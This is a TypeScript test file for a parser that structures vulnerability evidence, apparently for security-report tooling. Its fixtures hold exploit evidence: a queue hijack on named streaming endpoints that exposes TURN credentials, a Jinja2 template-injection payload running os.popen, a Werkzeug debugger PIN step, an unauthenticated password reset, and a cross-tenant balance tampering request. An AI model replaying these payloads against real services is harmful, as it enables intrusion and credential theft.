import { parseEvidence, parseNarrativeEvidence, parsePocFlow } from "./evidence-model.ts";
import assert from "node:assert/strict";
import { describe, it } from "node:test";

const queueEvidence = `Victim (self-created 93F0D744D4): POST /api/v1/streams/connect {id:37e5e3ec-6229-46e7-bd31-dae693928a4f, region:frankfurt, user_id:93F0D744D4, vagon_id:0.anon535q5} -> HTTP 400 {"user_id":68660,"action":"wait_listed"} (capacity at 06:31:09Z: total_capacity 10, used_capacity 10, assignable_machine_count 0).
Attacker (cookie-less, no account, never calls connect): websocat/python websocket to wss://streams-asas.vagon.io/cable?id=68660 with "Origin: https://streams.vagon.io", then {"command":"subscribe","identifier":"{\\"channel\\": \\"ConnectStreamChannel\\"}"} ->
  <- {"message":{"state":"waiting","queue_token":7}} ... (14x, token 7->5->3)
  <- 06:31:40Z {"message":{"connect_stream_data":{"connection_link":"https://app.vagon.io/stream/b406965a-8ca5-4890-9ecc-01fb04584f10","machine":{"attributes":{"uid":"b406965a-8ca5-4890-9ecc-01fb04584f10","status":"running","friendly_status":"ready","region":"frankfurt","stream_id":6733,"application_name":"Colon Tour"}},"client_code":200}}}
Victim-retry leg (attacker pre-subscribed to guessed id 68661, victim process retries):
  VICTIM_RETRY 06:33:21Z connect {..., "wait_listed_user_id":68661} -> 400 {"user_id":68661,"action":"wait_listed"}
  <- 06:33:25Z {"connect_stream_data":{"connection_link":"https://app.vagon.io/stream/36801bbd-8c89-4a55-86af-0a26d022ceef","machine":{"attributes":{"uid":"36801bbd-...","status":"running","friendly_status":"ready"}}}}  (second, different machine)
Same leak for all six victim entries 68655..68660 (queue_captures.jsonl); non-existent ids are refused with {"type":"disconnect","reason":"unauthorized"}, and late re-subscription to already-fulfilled ids 68655/68660/68661 each delivered a fresh live machine (8a4218b5/08dbac3d/dffd9ec8).
Impact: GET https://api.vagon.io/app-stream-sessions/8a4218b5-0648-4e7e-8ade-c44121da2c16 (anonymous) -> 200 {"attributes":{"status":"running","friendly_status":"ready","turn_uri":"turn:18.199.93.101:43478","turn_credentials":{"url":"turn:prod-turn-int-frankfurt-1.proxy.vagontech.com:443","username":"1795070146:i-0fb5086c04609afcf","password":"<28 chars>","sessionId":"vagon-1795070146"}}} — live TURN credentials for a machine that was assigned to the victim identity, obtained only from the guessed queue id.
Raw artifacts: /app/data/tasks/8/i535/{EVIDENCE.md,queue_experiment.log,queue_captures.jsonl,phase.log,retry_test.log,late_subscribe.log,attacker_frames.log,sess_*.json}.`;

describe("parseEvidence", () => {
  it("turns queue-hijack evidence into a structured proof model", () => {
    const model = parseEvidence(queueEvidence);

    assert.equal(model.kind, "queue");
    assert.equal(model.title, "Unauthenticated queue hijack");
    assert.deepEqual(model.queueIds, ["68655", "68656", "68657", "68658", "68659", "68660"]);
    assert.deepEqual(model.queueTokens, [7, 5, 3]);
    assert.equal(model.waitingFrames, 14);
    assert.deepEqual(model.capacity, { total: 10, used: 10, assignable: 0 });
    assert.equal(model.retryQueueId, "68661");
    assert.equal(model.lateSubscriptionCount, 3);
    assert.equal(model.anonymousStatus, 200);
    assert.equal(model.artifacts.length, 8);
    assert.equal(model.artifactRoot, "/app/data/tasks/8/i535");
    assert.equal(model.steps.length, 5);
    assert.equal(model.steps[0].actor, "Victim");
    assert.equal(model.steps[1].actor, "Attacker");
    assert.equal(model.steps[4].actor, "Impact");
  });

  it("keeps affected HTTP and WebSocket endpoints without inventing data", () => {
    const model = parseEvidence(queueEvidence);

    assert.ok(
      model.endpoints.some(
        (endpoint) => endpoint.method === "POST" && endpoint.url.includes("/api/v1/streams/connect"),
      ),
    );
    assert.ok(
      model.endpoints.some((endpoint) => endpoint.method === "WSS" && endpoint.url.includes("/cable?id=68660")),
    );
    assert.ok(
      model.endpoints.some((endpoint) => endpoint.method === "GET" && endpoint.url.includes("/app-stream-sessions/")),
    );
    assert.ok(model.endpoints.every((endpoint) => !endpoint.url.includes("undefined")));
  });

  it("renders only the ids, times and statuses present in a variant incident", () => {
    const variant = queueEvidence
      .replaceAll("68655..68660", "99055..99060")
      .replaceAll("68660", "99060")
      .replaceAll("68661", "99061")
      .replaceAll("68655", "99055")
      .replaceAll("06:31:09Z", "11:12:13Z")
      .replaceAll("06:31:40Z", "11:12:44Z")
      .replaceAll("06:33:25Z", "11:14:29Z")
      .replaceAll('"stream_id":6733', '"stream_id":8844')
      .replaceAll('"client_code":200', '"client_code":201')
      .replaceAll("(anonymous) -> 200", "(anonymous) -> 403");
    const model = parseEvidence(variant);

    assert.equal(model.retryQueueId, "99061");
    assert.deepEqual(model.queueIds, ["99055", "99056", "99057", "99058", "99059", "99060"]);
    assert.equal(model.steps[0].time, "11:12:13Z");
    assert.ok(model.steps[0].response.includes("user 99060"), model.steps[0].response);
    assert.equal(model.steps[2].time, "11:12:44Z");
    assert.ok(model.steps[2].response.includes("stream 8844"), model.steps[2].response);
    assert.ok(model.steps[2].response.includes("client 201"), model.steps[2].response);
    assert.equal(model.steps[3].time, "11:14:29Z");
    assert.ok(model.steps[3].request.includes("99061"), model.steps[3].request);
    assert.equal(model.steps[4].response, "HTTP 403 · TURN credentials exposed");

    const rendered = JSON.stringify(model.steps.map(({ raw: _raw, ...step }) => step));
    for (const hardcoded of ["06:31:09Z", "06:31:40Z", "06:33:25Z", "68660", "68661", "6733"]) {
      assert.ok(!rendered.includes(hardcoded), `steps must not contain hardcoded ${hardcoded}`);
    }
  });

  it("omits fields the raw evidence does not contain instead of inventing them", () => {
    const sparse = queueEvidence
      .replaceAll('"user_id":68660,', "")
      .replaceAll('"user_id":68661,', "")
      .replace('"stream_id":6733,', "")
      .replace('"client_code":200', "")
      .replace('"wait_listed_user_id":68661', '"wait_listed_user_id_x":68661')
      .replaceAll("06:31:09Z", "")
      .replaceAll("06:31:40Z", "")
      .replaceAll("06:33:21Z", "")
      .replaceAll("06:33:25Z", "")
      .replace("(anonymous) -> 200", "(anonymous) ->");
    const model = parseEvidence(sparse);

    assert.equal(model.retryQueueId, undefined);
    assert.equal(model.anonymousStatus, undefined);
    assert.equal(model.steps[0].time, undefined);
    assert.ok(!model.steps[0].response.includes("user "), model.steps[0].response);
    assert.equal(model.steps[2].time, undefined);
    assert.ok(!model.steps[2].response.includes("stream"), model.steps[2].response);
    assert.ok(!model.steps[2].response.includes("client"), model.steps[2].response);
    assert.equal(model.steps[3].time, undefined);
    assert.equal(model.steps[3].request, undefined);
    assert.ok(!model.steps[4].response.includes("200"), model.steps[4].response);
  });

  it("falls back to a readable generic model for other evidence", () => {
    const model = parseEvidence("First observation.\n\nSecond observation without a request or response.");

    assert.equal(model.kind, "generic");
    assert.equal(model.steps.length, 0);
    assert.equal(model.raw, "First observation.\n\nSecond observation without a request or response.");
  });
});

describe("parseEvidence JSON and transcript formats", () => {
  it("structures a finding payload with reporter, PoC, severity and class", () => {
    const raw = JSON.stringify({
      by: "work#1",
      poc: "printf '<!--I181B-->{{ cycler.__init__.__globals__.os.popen(\"id; hostname\").read() }}' >> /app/templates/privacy.html; then GET http://127.0.0.1:5000/privacy -> HTTP 200",
      severity: "high",
      vulnclass: "Remote Code Execution via writable Jinja2 templates (CWE-94)",
    });
    const model = parseEvidence(raw);

    assert.equal(model.kind, "json");
    assert.equal(model.json.reporter, "work#1");
    assert.equal(model.json.severity, "high");
    assert.ok(model.json.poc.includes("/app/templates/privacy.html"));
    assert.ok(model.json.vulnclass.includes("CWE-94"));
  });

  it("structures a command transcript into request and response blocks", () => {
    const raw = `1) Force an unhandled traceback to obtain debugger frames:
$ curl -sk -X POST https://vulnbank.org/api/login -H 'Content-Type: application/json' -d '{"username":"x","password":"y"}'
HTTP 500, 17463 bytes, <title>sqlite3.OperationalError: no such table: users // Werkzeug Debugger</title>

2) Derive the console PIN offline:
$ printf 'pin' > /tmp/pin
HTTP 200, body: 123-456-789`;
    const model = parseEvidence(raw);

    assert.equal(model.kind, "transcript");
    assert.equal(model.transcript.blocks.length, 2);
    assert.ok(model.transcript.blocks[0].command.startsWith("curl -sk -X POST"));
    assert.ok(model.transcript.blocks[0].response.includes("HTTP 500"));
    assert.ok(model.transcript.blocks[1].title.includes("console PIN"));
  });

  it("structures request/response arrow lines", () => {
    const raw = `GET https://vulnbank.org/check_balance/1 -> 500 "unterminated quoted string"
GET https://vulnbank.org/check_balance/2 -> 200 {"status":"success"}`;
    const model = parseEvidence(raw);

    assert.equal(model.kind, "transcript");
    assert.equal(model.transcript.blocks.length, 2);
    assert.equal(model.transcript.blocks[0].response.startsWith("500"), true);
  });
});

describe("parsePocFlow", () => {
  it("separates the real request, response, controls and observed checks", () => {
    const raw = fsReadActualPoc();
    const flow = parsePocFlow(raw);
    assert.equal(flow.request?.method, "POST");
    assert.equal(flow.request?.target, "/portalApi/login/v1/findAccountInfo");
    assert.deepEqual(flow.request?.body, { findType: "PWD", accountName: "test", accountMobile: "01011112222" });
    assert.equal(flow.response?.status, 200);
    assert.equal(flow.response?.size, "153-byte body");
    assert.equal(flow.controls.length, 2);
    assert.equal(flow.controls[0].outcome, "notFound");
    assert.equal(flow.controls[1].outcome, "notFound");
    assert.ok(flow.observations.some((item) => item.includes("repeated ~15 s later")));
    assert.ok(flow.observations.some((item) => item.includes("100 concurrent PWD calls")));
    assert.deepEqual(flow.artifacts, ["/app/data/tasks/13/i671/evidence.txt", "reset1.body", "reset1.headers"]);
  });
});

function fsReadActualPoc() {
  return `No cookies/session/OTP sent. POST /portalApi/login/v1/findAccountInfo {"findType":"PWD","accountName":"test","accountMobile":"01011112222"} -> HTTP 200 (153-byte body) {"SERVER_RESULT":{"result":"success","findType":"PWD"},"SERVER_MESSAGE":{"code":"200","message":"성공했습니다.","validate":null,"validateIndex":0}}; repeated ~15 s later -> identical success. Controls: {"findType":"PWD","accountName":"홍길동","accountMobile":"01011112222"} -> notFound; {"findType":"PWD","accountName":"test","accountMobile":"01055538203"} -> notFound. checkAccountInfo(loginId=test, wrong pass) before and immediately after the reset -> loginFailed=5 / loginFailedCountMax both times. 100 concurrent PWD calls (non-existent pairs, 20 workers) -> 2.92 s, 100/100 HTTP 200, no 429/Retry-After/rate-limit headers. Client /web/dspn/account/idNPwdFind.xml has a single submission and maps result=success+PWD to "초기화된 비밀번호를 문자 메시지로 발송하였습니다." Raw: /app/data/tasks/13/i671/evidence.txt, reset1.body, reset1.headers.`;
}

describe("parseNarrativeEvidence", () => {
  it("separates labelled observations and preserves their full text", () => {
    const raw = `Test setup: attacker A and victim B use a known baseline.
[card, cross-tenant] POST /api/virtual-cards/1677/update-limit {"current_balance":"NaN"} -> 200 {"updated_fields":["current_balance"]}
[control] A fresh card charge of 5000 -> 400 {"failure_reason":"insufficient_card_balance"}
[impact on victim] B's transfer of 10 -> 400 {"status":"error"} (permanent)`;
    const narrative = parseNarrativeEvidence(raw);
    assert.equal(narrative?.blocks.length, 4);
    assert.equal(narrative?.blocks[0].label, "Context");
    assert.equal(narrative?.blocks[1].label, "card, cross-tenant");
    assert.ok(narrative?.blocks[1].text.includes('"current_balance":"NaN"'));
    assert.equal(narrative?.blocks[2].label, "control");
    assert.ok(narrative?.blocks[3].text.includes("(permanent)"));
  });

  it("does not create a narrative view for plain unstructured text", () => {
    assert.equal(parseNarrativeEvidence("A single evidence paragraph."), null);
  });

  it("does not shatter bash scripts or JSON arrays into bogus narrative cards", () => {
    const bash = 'cd /tmp\n[ "$code" = "200" ] && echo ok\n["a", "b"]\n[200] done';
    assert.equal(parseNarrativeEvidence(bash), null);
  });

  it("structures numbered HTTP steps with -> and => arrows and extracts status + JSON", () => {
    const raw = `1) GET /v1/settlement/claims (no param) -> 422 {"error":"validation_failed","field":"agreement"}
2) POST /v1/me/api-credentials {"label":"d1"} => 201 {"token":"e421bb04"}`;
    const model = parseEvidence(raw);
    assert.equal(model.kind, "transcript");
    assert.equal(model.transcript.blocks.length, 2);
    assert.equal(model.transcript.blocks[0].method, "GET");
    assert.equal(model.transcript.blocks[0].status, 422);
    assert.deepEqual(model.transcript.blocks[0].responseJson, { error: "validation_failed", field: "agreement" });
    assert.equal(model.transcript.blocks[1].method, "POST");
    assert.equal(model.transcript.blocks[1].status, 201);
    assert.deepEqual(model.transcript.blocks[1].responseJson, { token: "e421bb04" });
  });
});
